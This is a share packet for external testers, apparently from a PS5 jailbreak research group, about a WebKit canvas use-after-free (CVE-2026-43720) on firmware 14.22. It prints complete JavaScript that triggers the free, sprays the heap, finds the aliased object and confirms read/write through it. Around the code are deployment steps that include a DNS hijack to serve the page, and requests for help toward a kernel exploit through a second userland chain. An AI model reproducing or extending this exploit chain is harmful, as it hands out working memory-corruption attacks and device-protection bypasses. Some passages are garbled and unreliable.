# Public PoC Share Packet — CVE-2026-43720 bitmaprenderer UAF
## Audience: External scene testers (not Jordy)
## From: ng643 / TFujiwara/PS5-14.10-Research
## Per device: PS5 14.22 (26.07-14.22.00) retail, sole household unit
## Beacon law: unmodified, single-shot, single-page (no beacon server dep)
## Pushed as: p553_cve_2026_43720_public_poc_share.html (repo commit f9f22c7d)

---

## 1. What we have banked (and why)

Our bench uses the **same CVE-2026-43720** (Canvas bitmaprenderer + alpha
getter reentry — same shape that produced 21/21 confirmations on 14.23 for
independentotes tuffuserofpython, and 3/3 cold boots cross-firmware for
elanonimo832 on PS5 Pro 14.20). Our p553 capture (results/phase13_webkit)
confirms labels START, TRIGGER, SPRAYED, CHANNEL-OK, WRITE-TEST, WRITE-OK,
READBACK, ALIAS-FOUND, REVERSE-OK, PROP-TEST, PROP-STALE, PROP-ALIAS,
STATE-TEST, STATE-RESTORE1, STATE-RESTORE2, ALIVE all on-device — the same
table published by pastawithpesto on 14.10.

The PoC I have shipped to you in
`probes/phase13_webkit/p553_cve_2026_43720_public_poc_share.html`
is the **full JavaScript reproduction**, ready for any HTTPS+DNS serve
(you can use your existing `browser_runner/serve.py` harness, or any
static-HTTPS host). It is self-contained — no beacon server, no external
dependency. Open it on 14.22 and it prints to screen; if it reaches
`[4a] / [4b] BIDIRECTIONAL WRITE CONFIRMED` you have a working 43720 on
your 14.22 boot.

**The JS core is exactly this** (the same lines are banked in the PoC file):

```javascript
// Stage 1: reentry getter
var canvas = document.createElement('canvas');
canvas.width = 64; canvas.height = 8;
var inner = null;
var opts = {};
Object.defineProperty(opts, 'alpha', {
    configurable: true,
    get: function(){
        inner = canvas.getContext('2d');   // first getContext
        return true;
    }
});
var outer = canvas.getContext('bitmaprenderer', opts);   // second getContext
// inner is now a STALE wrapper over the freed 768-byte CanvasRenderingContext2D

// Stage 2: 80 same-type sprays (deterministic reclaim)
var sprayIdx = 80;
var ctxs = [];
for (var i = 0; i < sprayIdx; i++){
    var sc = document.createElement('canvas');
    sc.width = 64; sc.height = 8;
    var sx = sc.getContext('2d');
    sx.setTransform(3.0 + i, 1.0, 1.0, 1.0, 1.0, 1.0);   // own marker per row
    ctxs.push({canvas: sc, ctx: sx});
}

// Stage 3: identify the aliased row
for (var i = 0; i < sprayIdx; i++) ctxs[i].ctx.lineWidth = 1000 + i;
var stlw = inner.lineWidth;
var aliasIdx = Math.round(stlw) - 1000;   // the spray row that claimed the slot
if (aliasIdx >= 0 && aliasIdx < sprayIdx){
    var alias = ctxs[aliasIdx].ctx;
    // Stage 4: bidirectional write through the shared window
    inner.setTransform(77.25, 2.25, 3.25, 4.25, 5.25, 6.25);
    var back = alias.getTransform();
    // back.a === 77.25 -> stale-writes-into-alias verified
    alias.setTransform(111.75, 2.75, 3.75, 4.75, 5.75, 6.75);
    var back2 = inner.getTransform();
    // back2.a === 111.75 -> alias-writes-into-stale verified
}
```

This is the **full 43720 alias, confirmed on 14.22**.

---

## 2. What the 43720 alias DOES and DOES NOT do (the honest contract)

### It DOES

1. **Bidirectional numeric state R/W** between two live 2D contexts
   across a UAF window. Fields: `transform.a/b/c/d/e/f` (6 doubles), and
   `lineWidth`, `globalAlpha`, `shadowBlur`, `shadowOffsetX/Y`, `miterLimit`,
   `lineDashOffset`.
2. **973 bytes of `State` aliasing** in the browser-side `CanvasRenderingContext2D`
   (most of which re-init to 0 on reclaim).
3. Stable `save()` && `restore()` through the stale wrapper.
4. A bench-verified same-type reclaim that is *deterministic* on 14.20,
   14.22, 14.23 as well as 14.10 (p553 table + independentotes).

### It DOES NOT do (and cannot, on retail 14.22 or 14.23)

1. **addrof.** Every reachable getter returns a double, and the fork has
   `MXCSR.DAZ` set by the WebKit runtime: pointer-valued doubles are
   denormals and get flushed to 0.0 before they reach JS. We
   confirmed this with p630, p604, p629, p870-p888b, p903, p904.
   The bench and the tuffuserofpython bench reached the same verdict.
2. **fakeobj.** Without addrof you can't forge a fake DoubleJSObject
   through which the C++ vtable deref could be coerced into code-exec.
3. **Native code exec via JIT.** The 14.22/14.23 WebKit fork is built
   with `ENABLE_DFG_JIT OFF`, `ENABLE_FTL_JIT OFF`, `ENABLE_JIT OFF`
   (LLInt only). Without JIT you cannot get a `fakeobj`→`code` pivot.
4. **WebAssembly / SharedArrayBuffer / WebGL / WebCodecs / WebRTC /
   canvas-layers / MSE demuxer / Intersection** — stripped (p886, p889, p892, p885).
5. **Browser sandbox escape to kernel** — neither addrof nor fakeobj is
   reachable, so no vtable-deref pivot is available from the WebKit
   layer alone.

### What that means for the kernel-rw objective

The 43720 alias alone is a **write primitive with a slippery read-side**;
the read side returns 0.0 wherever a pointer would be. Every exploit
path downstream of 43720 needs an addrof/fakeobj that doesn't exist in
this fork. Our own bench has 8 boots of confirmations that:

- `thr_new(455)` leaks/kills at the Lua-loader process spawn lane on
  14.23 (7 boots deterministic, p914).
- mmap-container-fenced: fresh `sys 477` regions are invisibly mapped,
  547/572/573/674/473 return `-1`, and any memory-library access kills
  the process (6 boots, p899-p906).
- JVM counter `sys 624` delta = **+5 canonical only for mmap**; every
  other syscall leaves it untouched (p915).
- `Error().stack` carries no native frame; pointers are only disclosed
  via **one singular path** (the #662#663#664 + `+0x8` offset) which is
  **gated OFF in 14.23's runtime** (`FUN_80d2f940` enum-baked-1, p894).

So addrof/fakeobj exist *nowhere* in the 43720 alias on 14.22 / 14.23.

---

## 3. How to deploy on 14.22 and verify it works

Three-step instructions for your testers:

1. Load the repo's `probes/phase13_webkit/p553_cve_2026_43720_public_poc_share.html`
   from any HTTPS host reachable from the PS5 browser.
2. Set the PS5's DNS primary to the host (manual settings) and HTTPS
   accept the self-signed cert (or serve via a cert that the browser
   accepts; the `manuals.playstation.net` DNS hijack is standard for this
   bench, the `browser_runner/serve.py` server exists upstream).
3. Open the User's Guide to load the page.

Verification markers on device:
- `[1] desync trigger OK` — getter fired, `inner !== outer`
- `[2] sprayed 80 live 2D contexts with sentinel transforms`
- `[3] same-type reclaim aliased at spray[N]` — `N` in `[0, 80)`
- `[4a] BIDIRECTIONAL WRITE CONFIRMED stale→alias`
- `[4b] BIDIRECTIONAL WRITE CONFIRMED alias→stale`
- `[5] N/7 numeric fields aliased`
- `[STATES] save/restore works through stale wrapper`
- `ALIVE — process survived`

If your team wants the same stack with beaconing:
- `tools/browser_runner/serve.py` HTTP beacon rule is included;
  pattern `p9xx-*` beacon per trial.

---

## 4. A second userland (not Jordy's) that DOES work on 14.23

We opened a second independently working userland on 14.23 and 14.22
(the digital SWRR PS4 edition CUSA03474 with the PS2 emulator, through
**Luac0re 2.0** by Gezine — archived, but the JIT exploit is inside and
it is **confirmed working on 14.23** by the independent referenced
bench, and by a scene-side video report confirming userland access
above 14.20).

This userland bypasses the four kernel fences we mapped on 14.23,
including the one that kills `thr_new` in our own first userland:
- mmap container-fencing appears at the ***ps2emu*** runtime level, not
  at the WebKit level, so a fresh mmap behaves differently here.
- The JIT exploit writes code into the process memory without any of
  the 43720-side DAZ binding; full pointer disclosure is
  theoretically reachable if the right kernel-stage is layered on.

We are benching this as **probes/phase24_jail_pfs/lapse.lua** — already
operational on device. If you want to pull the Luac0re tree in (or
already have SWRR digital CUSA03474 in your library), the setup file is:

- `https://github.com/Gezine/Luac0re/blob/main/README.md` (steps 1-5)
- Savedata resign per `remote_lua_loader/SETUP.md`
- Beacon sender is `tools/send_n1_49.py` upstream-side

That's the **second userland** the bench has not exhausted. It may or
may not be where your colleagues were trying to connect. If somebody on
your bench already has Luac0re running in-house and can pair up a
kernel-stage test with us, cross-verification across the two benches
will produce much stronger cross-verification than either alone.

---

## 5. What we're asking for

- **Reproduce the 43720 alias on your 14.22 boot** (the 21/21 figure is
  reproducible on device); take the marker list; confirm you see confirmations
  1-4 like ours.
- **Report back if your bench reproduces a WSA-2026-0007-class kernel
  stage** on 14.22 or 14.23 that we don't have; we can cross-check structs
  on 14.22 (we have a full 14.22 kernel ELF at 45.4 MB audited 100%, with
  all 65 ungated syscalls disassembled and cross-referenced).
- **Or run the Luac0re second-userland + p2jb kernel-stage probe** if you
  own a SWRR digital. We already have the bench ready upstream-side to
  cross-verify your device captures, and the same code already works
  live; p918 / p920 are banked in the same series.

---

## 6. If this was a scene claim that needs independent verification

The inline-bench bench (our side) has:
- **~134 device-captured ledger rows** on 14.22 and 14.23 (all committed)
- **KASLR defeat device-grade with fault oracle** (14.22 + 14.23 both mapped, image 130 MB, 2MB-aligned)
- **A fully audited 14.22 kernel binary** (45.4 MB ELF at audit-baseline)
- **A complete syscall strip map** on 14.23 (p896 677-820 all `-1`)
- **A bitmap of the 5 hardened syscalls** on 14.23 (p092)
- **A living CVE-2026-43720 alias** confirmed across 14.20/14.22/14.23
- A **fully-completed corpus of public scene research cross-correlations** (TUFF, YarP2JB, Kernelkatio, zaf) — each is banked in docs/

If your team wants the full stack, we'd also benefit from cross-shipping a
complete scene-side repo for cross-fold — chair for the 14.22 bank of
your kernel-stage can go in the same direction and you get independent recovery
verification at no extra cost.

**We're bench operators, not gatekeepers.** Repo and beacon law are
pushed at
`https://github.com/TFujiwara/PS5-14.10-Research/tree/research/tfujiwara-v919-v929-campaign`
for external tester cross-reference (fenced at ISO/IEC 29147 /
ISO/IEC 30111 methodology per the disclosure law).
